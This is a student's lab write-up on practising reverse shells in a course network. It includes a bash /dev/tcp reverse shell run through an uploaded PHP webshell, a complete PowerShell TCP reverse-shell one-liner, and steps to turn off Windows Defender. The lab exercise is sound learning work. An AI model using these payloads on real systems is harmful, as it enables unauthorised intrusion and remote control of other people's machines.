Table of Contents:
* Intro
  * [Overview and Goals](#overview-and-goals)
* Technical Content
  * [Pippin Reverse Webshell](#pippin-reverse-webshell)
  * [Reverse Shell on Windows](#reverse-shell-on-windows)
* Conclusion
  * [Troubleshooting](#troubleshooting)
  * [Reflection](#reflection)
***
#### Overview and Goals
I set out to practice reverse shells in Windows and using native tools.
***
#### Pippin Reverse Webshell
* Through my uploaded webshell on Pippin (http://10.0.5.25/uploads/webshell.php), I accessed my kali box
  * First I started a ncat session on my kali box on port 4449
  * Next, I accessed by webshell using the link above and typed the following:
    * `/bin/bash -i >& /dev/tcp/10.0.17.28/4449 0>&1`
  * I can now run commands through nc
    * <img width="619" height="558" alt="image" src="https://github.com/user-attachments/assets/b112b449-fc41-4049-8847-06b1c239393e" />
***
#### Reverse Shell on Windows
* Accessing Windows via Chrome Remote Desktop > Kali > FreeRDP
  * [xfreerdp guide](https://github.com/rune-seregina/sec335-sp26/wiki/Mod-2-%E2%80%90-Port-Scanning#windows-ip-and-rdp-setup)
  * `xfreerdp3 v:/10.0.17.49 u:/champuser`
  * domain: cyber.local, enter password
* Turning off Windows Defender
  * Settings > Windows Security > Virus and Threat Protection > Manage Settings > Turn off all options
* cmd.exe
```
powershell -c "$client = New-Object System.Net.Sockets.TCPClient(‘10.0.17.28’,4449); $stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0}; while(($i = $stream.Read($bytes, 0, $bytes.length)) -ne 0){;$data= (New-Object -TypeName System.Text.ASCIIENcoding).GetString($bytes,0,$i);$sendback = (iex $data 2>&1 | Out-String);$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()"
```
* Failed attempt before turning off Windows Defender
* <img width="774" height="83" alt="image" src="https://github.com/user-attachments/assets/bd6a35a6-661c-449e-8598-b984fcd21d39" />

***
